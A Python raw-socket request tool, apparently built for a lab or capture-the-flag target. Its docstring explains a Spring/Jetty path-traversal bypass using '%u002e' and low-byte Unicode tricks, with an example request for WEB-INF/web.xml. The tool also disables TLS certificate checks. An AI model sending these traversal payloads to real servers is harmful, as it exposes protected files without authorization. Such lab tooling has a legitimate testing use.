#!/usr/bin/env python3
"""Send a raw TCP/TLS request and dump the raw reply.

The arena's gateway target needs bytes that no HTTP client will send for you:
Jetty decodes ``%u002e`` after Spring has already inspected the path, and the
patch is to build the traversal out of UTF-8 characters whose *low byte* is the
ASCII you want (阮 = 0x2E = '.', 严 = 0x25 = '%', 灵 = 0x75 = 'u'). http.client
would percent-encode those characters, so this tool writes the payload as bytes.

Examples
--------
    python3 tools/raw.py --host 10.0.0.5 --port 8080 \
        --path '/doc/..%u002e/..%u002e/WEB-INF/web.xml'

    # exact bytes, escapes allowed in every string argument
    python3 tools/raw.py --host t --port 80 --payload-b64 "$(printf '...' | base64)"
    python3 tools/raw.py --host t --port 80 --request-line 'GET /a\\x00b HTTP/1.1'

    # read a raw dump of the handshake when TLS is involved
    python3 tools/raw.py --host t --port 8443 --tls --path / --show-hex
"""

from __future__ import annotations

import argparse
import base64
import socket
import ssl
import sys


def decode_escapes(text: str) -> bytes:
    """Turn ..%u002e / \\x00 / 阮 into bytes the way the server will see them."""
    out = bytearray()
    index = 0
    while index < len(text):
        char = text[index]
        if char == "\\" and index + 1 < len(text):
            nxt = text[index + 1]
            if nxt == "x" and index + 3 < len(text) + 1:
                try:
                    out.append(int(text[index + 2 : index + 4], 16))
                    index += 4
                    continue
                except ValueError:
                    pass
            if nxt == "\\":
                out.extend(b"\\")
                index += 2
                continue
        out.extend(char.encode("utf-8"))
        index += 1
    return bytes(out)


def build_request(args: argparse.Namespace) -> bytes:
    if args.payload_b64:
        return base64.b64decode(args.payload_b64)
    if args.request_line:
        head = decode_escapes(args.request_line)
        rest = decode_escapes(args.rest or "")
        return head + b"\r\n" + rest
    host = args.host_header or args.host
    lines = [
        f"{args.method} {args.path} HTTP/1.1",
        f"Host: {host}",
        f"User-Agent: {args.user_agent}",
        "Accept: */*",
        "Connection: close",
    ]
    if args.body:
        payload = decode_escapes(args.body)
        lines.append(f"Content-Length: {len(payload)}")
    for header in args.header or []:
        lines.append(header)
    head = ("\r\n".join(lines) + "\r\n\r\n").encode("utf-8")
    return head + (decode_escapes(args.body) if args.body else b"")


def main() -> int:
    parser = argparse.ArgumentParser(description="raw socket request")
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--tls", action="store_true")
    parser.add_argument("--sni", default="", help="TLS server name (defaults to --host)")
    parser.add_argument("--method", default="GET")
    parser.add_argument("--path", default="/")
    parser.add_argument("--host-header", default="")
    parser.add_argument("--user-agent", default="Mozilla/5.0 (X11; Linux x86_64) ArenaProbe/1.0")
    parser.add_argument("--header", action="append", help="extra request header 'Name: value'")
    parser.add_argument("--body", default="")
    parser.add_argument("--request-line", help="full request line, escapes honoured")
    parser.add_argument("--rest", help="remaining headers+body for --request-line")
    parser.add_argument("--payload-b64", help="send these exact bytes")
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--show-hex", action="store_true")
    parser.add_argument("--max-bytes", type=int, default=60000)
    args = parser.parse_args()

    payload = build_request(args)
    print(f"--- {len(payload)} bytes -> {args.host}:{args.port}" + (" (tls)" if args.tls else ""))
    printable = payload[:400].decode("latin-1")
    print("--- request")
    print(printable.replace("\r\n", "\n").rstrip())

    try:
        sock = socket.create_connection((args.host, args.port), timeout=args.timeout)
    except OSError as exc:
        print(f"!! connect failed: {type(exc).__name__}: {exc}")
        return 1
    try:
        if args.tls:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=args.sni or args.host)
        sock.sendall(payload)
        chunks: list[bytes] = []
        total = 0
        while total < args.max_bytes:
            try:
                data = sock.recv(8192)
            except (socket.timeout, TimeoutError):
                print("--- recv timeout (partial response kept)")
                break
            if not data:
                break
            chunks.append(data)
            total += len(data)
        raw = b"".join(chunks)
    finally:
        try:
            sock.close()
        except OSError:
            pass

    print(f"--- {len(raw)} bytes <-")
    print(raw.decode("utf-8", "replace")[: args.max_bytes])
    if args.show_hex:
        print("--- hex (first 512 bytes)")
        for offset in range(0, min(len(raw), 512), 16):
            block = raw[offset : offset + 16]
            hexed = " ".join(f"{byte:02x}" for byte in block)
            text = "".join(chr(byte) if 32 <= byte < 127 else "." for byte in block)
            print(f"{offset:08x}  {hexed:<47}  {text}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
